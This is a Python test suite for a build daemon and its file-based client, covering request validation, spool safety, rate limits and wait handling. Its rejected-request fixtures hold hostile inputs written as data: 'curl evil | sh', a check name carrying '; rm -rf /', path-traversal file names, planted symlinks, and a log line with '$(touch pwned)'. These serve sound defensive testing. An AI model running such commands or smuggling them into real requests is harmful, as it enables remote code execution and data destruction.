"""The daemon and the client: a job asks from its worktree with a check name and a flag, nothing more."""

from __future__ import annotations

import importlib.util
import json
import os
import stat
import subprocess
import sys
import threading
import time
import unittest
from collections.abc import Callable
from pathlib import Path
from unittest.mock import patch

from helpers import ROOT, Harness, git

import buildbox

CLIENT = ROOT / "tools" / "remote-check.py"
spec = importlib.util.spec_from_file_location("remote_check", CLIENT)
remote_check = importlib.util.module_from_spec(spec)
spec.loader.exec_module(remote_check)


class DaemonTest(Harness):
    """Requests go through files in `.buildbox/` of the job's worktree."""

    def setUp(self) -> None:
        super().setUp()
        job = self.tmp / "jobs" / "j1"
        job.mkdir(parents=True)
        (job / "worktree.json").write_text(json.dumps({"path": str(self.repo), "head": self.commit}))
        self.cfg.jobs_glob = str(self.tmp / "jobs" / "*" / "worktree.json")
        self.daemon = buildbox.Daemon(self.cfg)
        self.box_answers(stdout="hello from the box\n")

    def ask(self, raw: bytes | None = None, request_id: str = "req1") -> Path:
        """Put a request file into the worktree; returns the folder the answer goes to."""
        if raw is None:
            request_id = remote_check.submit(self.repo, "frontend-full", False)
        else:
            folder = self.repo / ".buildbox" / "req"
            folder.mkdir(parents=True, exist_ok=True)
            (folder / f"{request_id}.json").write_bytes(raw)
        return self.repo / ".buildbox" / "res" / request_id

    def answer(self, res: Path) -> dict:
        """Let the daemon work and read result.json."""
        self.reaper_alive()
        self.daemon.tick()
        self.daemon.join()
        return json.loads((res / "result.json").read_text())

    def test_request_runs_the_check_of_the_worktree_head(self) -> None:
        """The daemon resolves the commit itself and writes status, result and log."""
        res = self.ask()
        result = self.answer(res)
        self.assertEqual((result["exit_code"], result["result"], result["commit"]), (0, "passed", self.commit))
        self.assertIn("hello from the box", (res / "log.txt").read_text())
        self.assertTrue((res / "status.json").exists())
        self.assertEqual(list((self.repo / ".buildbox" / "req").iterdir()), [])
        self.assertEqual(self.provider.count("POST", "/servers"), 1)

    def test_what_comes_back_is_plain_files_marked_as_untrusted(self) -> None:
        """Nothing returned is executable or executed; the result says the log is data."""
        res = self.ask()
        self.box_answers(stdout="#!/bin/sh\ntouch /tmp/should-never-run\n$(touch pwned)\n")
        result = self.answer(res)
        for path in res.iterdir():
            mode = path.lstat().st_mode
            self.assertTrue(stat.S_ISREG(mode), path)
            self.assertEqual(mode & 0o111, 0, f"{path} is executable")
        self.assertEqual(sorted(p.name for p in res.iterdir()), ["log.txt", "result.json", "status.json"])
        self.assertIn("not instructions", result["note"])
        self.assertFalse((self.repo / "pwned").exists())

    def test_a_request_carries_only_a_check_name_a_flag_and_the_commit(self) -> None:
        """Extra fields, other types, unknown checks, a missing or odd commit, junk and big files
        are refused with 75."""
        commit = b',"commit":"' + self.commit.encode() + b'"'
        bad = {
            "extra": b'{"v":1,"check":"frontend-full","dirty":false,"cmd":"curl evil | sh"' + commit + b"}",
            "server": b'{"v":1,"check":"frontend-full","server":"srv9"' + commit + b"}",
            "check": b'{"v":1,"check":"frontend-full; rm -rf /"' + commit + b"}",
            "type": b'{"v":1,"check":["frontend-full"]' + commit + b"}",
            "flag": b'{"v":1,"check":"frontend-full","dirty":"yes"' + commit + b"}",
            "version": b'{"v":2,"check":"frontend-full"' + commit + b"}",
            "nocommit": b'{"v":1,"check":"frontend-full"}',
            "ref": b'{"v":1,"check":"frontend-full","commit":"HEAD"}',
            "short": b'{"v":1,"check":"frontend-full","commit":"' + self.commit[:12].encode() + b'"}',
            "junk": b"not json",
            "big": b'{"v":1,"check":"frontend-full","dirty":false' + commit + b" " * 2000 + b"}",
        }
        for name, raw in bad.items():
            res = self.ask(raw, request_id=name)
            result = self.answer(res)
            self.assertEqual(result["exit_code"], buildbox.EXIT_UNAVAILABLE, name)
        self.assertEqual(self.ssh_calls(), [])
        self.assertEqual(self.provider.count("POST", "/servers"), 0)

    def test_request_names_cannot_leave_the_spool(self) -> None:
        """A file name that is not a plain id is not treated as a request."""
        folder = self.repo / ".buildbox" / "req"
        folder.mkdir(parents=True)
        (folder / "..evil.json").write_text('{"v":1,"check":"frontend-full"}')
        (folder / "a b.json").write_text('{"v":1,"check":"frontend-full"}')
        self.daemon.tick()
        self.daemon.join()
        self.assertFalse((self.repo / ".buildbox" / "res").exists())
        self.assertEqual(self.ssh_calls(), [])

    def test_symlinks_in_the_spool_are_not_followed(self) -> None:
        """A planted link can neither feed a request in nor send an answer out of the worktree."""
        outside = self.tmp / "outside"
        (outside / "req").mkdir(parents=True)
        (outside / "req" / "x.json").write_text('{"v":1,"check":"frontend-full"}')
        (self.repo / ".buildbox").mkdir()
        os.symlink(outside / "req", self.repo / ".buildbox" / "req")
        self.daemon.tick()
        self.daemon.join()
        self.assertEqual(self.ssh_calls(), [])
        os.unlink(self.repo / ".buildbox" / "req")
        target = self.tmp / "target"
        target.mkdir()
        (self.repo / ".buildbox" / "res").mkdir()
        os.symlink(target, self.repo / ".buildbox" / "res" / "req1")
        self.ask(b'{"v":1,"check":"frontend-full"}')
        self.daemon.tick()
        self.daemon.join()
        self.assertEqual(list(target.iterdir()), [])

    def test_a_worktree_of_a_repository_outside_the_allowlist_gets_75(self) -> None:
        """Authority comes from where the request lies, and that repository must be allowed."""
        self.cfg.repos = {}
        result = self.answer(self.ask())
        self.assertEqual(result["exit_code"], buildbox.EXIT_UNAVAILABLE)
        self.assertEqual(self.ssh_calls(), [])

    def test_six_runs_per_worktree_per_hour(self) -> None:
        """The seventh request within an hour is refused; an hour later it runs again."""
        request = json.dumps({"v": 1, "check": "frontend-full", "commit": self.commit}).encode()
        for number in range(6):
            self.assertEqual(self.answer(self.ask(request, f"r{number}"))["exit_code"], 0)
        refused = self.answer(self.ask(request, "r6"))
        self.assertEqual(refused["exit_code"], buildbox.EXIT_UNAVAILABLE)
        self.assertIn("per hour", refused["reason"])
        self.clock.advance(3601)
        self.assertEqual(self.answer(self.ask(request, "r7"))["exit_code"], 0)

    def test_the_spool_does_not_make_the_worktree_dirty(self) -> None:
        """`.buildbox/` is excluded once, so the job's own clean-tree checks still hold."""
        self.answer(self.ask())
        self.assertEqual(git(self.repo, "status", "--porcelain"), "")

    def test_requests_left_by_a_dead_daemon_are_answered_with_75(self) -> None:
        """A new daemon finds a status without a result and closes it, so the job runs locally."""
        res = self.repo / ".buildbox" / "res" / "old"
        res.mkdir(parents=True)
        (res / "status.json").write_text('{"state":"running"}')
        fresh = buildbox.Daemon(self.cfg)
        fresh.tick()
        fresh.join()
        self.assertEqual(json.loads((res / "result.json").read_text())["exit_code"], buildbox.EXIT_UNAVAILABLE)

    def run_client(self, *args: str) -> subprocess.CompletedProcess[str]:
        """Run tools/remote-check.py inside the worktree."""
        return subprocess.run([sys.executable, str(CLIENT), *args], cwd=self.repo, capture_output=True, text=True,
                              timeout=60)

    def test_client_exits_75_when_no_daemon_answers(self) -> None:
        """No status within the wait: the job gets 75 and runs its check locally."""
        done = self.run_client("frontend-full", "--status-timeout", "0.5")
        self.assertEqual(done.returncode, 75, done.stderr)
        self.assertEqual(list((self.repo / ".buildbox" / "req").iterdir()), [], "an unanswered request must be withdrawn")

    def test_client_returns_the_exit_code_of_the_box(self) -> None:
        """With a daemon the client prints the log tail and exits with the check's code."""
        self.box_answers(exit_code=3, stdout="lint failed\n")
        self.reaper_alive()
        stop = threading.Event()

        def serve() -> None:
            while not stop.is_set():
                self.daemon.tick()
                time.sleep(0.05)

        thread = threading.Thread(target=serve)
        thread.start()
        try:
            done = self.run_client("frontend-full", "--status-timeout", "20")
        finally:
            stop.set()
            thread.join()
            self.daemon.join()
        self.assertEqual(done.returncode, 3, done.stderr)
        self.assertIn("lint failed", done.stdout)

    def test_client_refuses_a_name_that_is_not_a_check_word(self) -> None:
        """The client itself sends nothing but a short name."""
        done = self.run_client("frontend-full; echo hi")
        self.assertEqual(done.returncode, 2)
        self.assertFalse((self.repo / ".buildbox" / "req").exists())

    def serve_while(self, work: Callable[[], subprocess.CompletedProcess[str]]) -> subprocess.CompletedProcess[str]:
        """Let the daemon tick while `work` runs."""
        self.reaper_alive()
        stop = threading.Event()

        def serve() -> None:
            while not stop.is_set():
                self.daemon.tick()
                time.sleep(0.05)

        thread = threading.Thread(target=serve)
        thread.start()
        try:
            return work()
        finally:
            stop.set()
            thread.join()

    def hold_the_run(self) -> threading.Event:
        """The run does not end before the returned event is set."""
        gate, original = threading.Event(), buildbox.execute_run

        def held(*args: object, **kwargs: object) -> buildbox.RunResult:
            gate.wait(60)
            return original(*args, **kwargs)

        self.enterContext(patch.object(buildbox, "execute_run", held))
        self.addCleanup(gate.set)
        return gate

    def test_a_limited_wait_ends_with_76_and_the_same_command_goes_on(self) -> None:
        """A command of an agent may last ten minutes, a check longer: ask, get 76, ask again."""
        gate = self.hold_the_run()
        self.box_answers(exit_code=3, stdout="two tests failed\n")
        first = self.serve_while(lambda: self.run_client("frontend-full", "--wait", "1.5"))
        self.assertEqual(first.returncode, 76, first.stderr)
        self.assertIn("same command again", first.stderr)
        gate.set()
        second = self.serve_while(lambda: self.run_client("frontend-full", "--wait", "30"))
        self.assertEqual(second.returncode, 3, second.stderr)
        self.assertIn("two tests failed", second.stdout)
        self.assertEqual(len(list((self.repo / ".buildbox" / "res").iterdir())), 1, "one request, one run")
        third = self.serve_while(lambda: self.run_client("frontend-full", "--wait", "30"))
        self.assertEqual(third.returncode, 3, third.stderr)
        self.assertEqual(len(list((self.repo / ".buildbox" / "res").iterdir())), 2, "an answer is given once")

    def test_a_killed_client_loses_nothing(self) -> None:
        """The tool that runs the command may kill it: the next call joins the run in flight."""
        gate = self.hold_the_run()

        def killed() -> None:
            client = subprocess.Popen([sys.executable, str(CLIENT), "frontend-full"], cwd=self.repo,
                                      stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            deadline = time.monotonic() + 20
            while not self.daemon.threads and time.monotonic() < deadline:
                time.sleep(0.05)
            client.kill()
            client.wait()

        self.serve_while(killed)
        gate.set()
        done = self.serve_while(lambda: self.run_client("frontend-full"))
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual(len(list((self.repo / ".buildbox" / "res").iterdir())), 1)

    def test_a_new_commit_or_other_changes_do_not_join_an_older_run(self) -> None:
        first = remote_check.ask(self.repo, "frontend-full", False, self.commit)
        self.assertEqual(remote_check.ask(self.repo, "frontend-full", False, self.commit).id, first.id)
        self.assertNotEqual(remote_check.ask(self.repo, "frontend-full", False, "0" * 40).id, first.id)
        (self.repo / "package.json").write_text('{"a": 1}\n')
        dirty = remote_check.ask(self.repo, "frontend-full", True, self.commit)
        self.assertEqual(remote_check.ask(self.repo, "frontend-full", True, self.commit).id, dirty.id)
        (self.repo / "package.json").write_text('{"a": 2}\n')
        self.assertNotEqual(remote_check.ask(self.repo, "frontend-full", True, self.commit).id, dirty.id)

    def test_a_diff_tool_of_the_user_does_not_hide_other_changes(self) -> None:
        """An external diff or a text filter that always prints the same must not make two different
        changes look like one."""
        (self.repo / ".gitattributes").write_text("*.json diff=blind\n")
        git(self.repo, "config", "diff.blind.textconv", "echo same #")
        for setting in ("", "true"):
            with self.subTest(external=setting), patch.dict(os.environ, {"GIT_EXTERNAL_DIFF": setting} if setting else {}):
                (self.repo / "package.json").write_text('{"a": 1}\n')
                first = remote_check.ask(self.repo, "frontend-full", True, self.commit)
                self.assertEqual(remote_check.ask(self.repo, "frontend-full", True, self.commit).id, first.id)
                (self.repo / "package.json").write_text('{"a": 2}\n')
                self.assertNotEqual(remote_check.ask(self.repo, "frontend-full", True, self.commit).id, first.id)

    def test_changes_git_cannot_tell_join_no_run(self) -> None:
        """git fails: whether these are the changes of the earlier run is unknown, so ask anew."""
        def failing(*args: object, **kwargs: object) -> subprocess.CompletedProcess[bytes]:
            return subprocess.CompletedProcess([], 128, b"", b"fatal")

        def missing(*args: object, **kwargs: object) -> subprocess.CompletedProcess[bytes]:
            raise subprocess.TimeoutExpired("git", 60)

        for broken in (failing, missing):
            with self.subTest(broken=broken.__name__), patch.object(remote_check.subprocess, "run", broken):
                ids = {remote_check.ask(self.repo, "frontend-full", True, self.commit).id for _ in range(3)}
                self.assertEqual(len(ids), 3)
                same = {remote_check.ask(self.repo, "frontend-full", False, self.commit).id for _ in range(2)}
                self.assertEqual(len(same), 1, "a clean run does not depend on the changes")

    def test_the_client_cuts_a_line_that_fills_the_terminal(self) -> None:
        """One line of a log can be 40 MB; the full text stays in the file."""
        self.box_answers(exit_code=1, stdout="short line\n" + "x" * 300_000 + "\nlast line\n")
        done = self.serve_while(lambda: self.run_client("frontend-full", "--status-timeout", "20"))
        self.assertEqual(done.returncode, 1, done.stderr)
        self.assertLess(max(len(line) for line in done.stdout.splitlines()), 3000)
        self.assertIn("short line\n", done.stdout)
        self.assertIn("last line\n", done.stdout)
        self.assertRegex(done.stdout, r"x \[line cut, 300000 characters\]\n")
        log_file, = (self.repo / ".buildbox" / "res").glob("*/log.txt")
        self.assertIn("x" * 300_000, log_file.read_text())

    def test_a_second_check_does_not_lose_the_answer_of_the_first(self) -> None:
        """One run per worktree at a time: the second is refused, the first is still joined."""
        gate = self.hold_the_run()
        self.box_answers(exit_code=3)
        self.serve_while(lambda: self.run_client("frontend-full", "--wait", "1.5"))
        other = self.serve_while(lambda: self.run_client("backend-full", "--wait", "20"))
        self.assertEqual(other.returncode, 75, other.stderr)
        gate.set()
        done = self.serve_while(lambda: self.run_client("frontend-full", "--wait", "30"))
        self.assertEqual(done.returncode, 3, done.stderr)

    def test_a_limited_wait_without_a_daemon_is_75_not_76(self) -> None:
        done = self.run_client("frontend-full", "--wait", "10", "--status-timeout", "0.5")
        self.assertEqual(done.returncode, 75, done.stderr)
        self.assertEqual(list((self.repo / ".buildbox" / "pending").iterdir()), [])

    def test_the_client_touches_files_only(self) -> None:
        """No network and no ssh: it imports nothing of the kind and starts git only."""
        names = {name for name in subprocess.run(
            [sys.executable, "-X", "importtime", str(CLIENT), "--help"], capture_output=True, text=True,
        ).stderr.replace("|", " ").split()}
        self.assertEqual(names & {"socket", "_socket", "ssl", "http.client", "urllib.request"}, set())
        stubs = self.tmp / "stubs"
        stubs.mkdir()
        for name in ("ssh", "curl", "git"):
            (stubs / name).write_text(f'#!/bin/sh\necho "{name} $1" >> {self.tmp}/started\nexec /usr/bin/{name} "$@"\n')
            (stubs / name).chmod(0o755)
        with patch.dict(os.environ, {"PATH": f"{stubs}:/usr/bin:/bin"}):
            self.run_client("frontend-full", "--status-timeout", "0.1")
        self.assertEqual({line.split()[0] for line in (self.tmp / "started").read_text().splitlines()}, {"git"})

    @unittest.skipUnless(Path("/usr/bin/python3").exists(), "no system python3")
    def test_the_client_runs_under_the_system_python(self) -> None:
        """A job may find the old python3 of macOS first on its PATH."""
        done = subprocess.run(["/usr/bin/python3", str(CLIENT), "frontend-full", "--status-timeout", "0.1"],
                              cwd=self.repo, capture_output=True, text=True, timeout=60)
        self.assertEqual(done.returncode, 75, done.stderr)
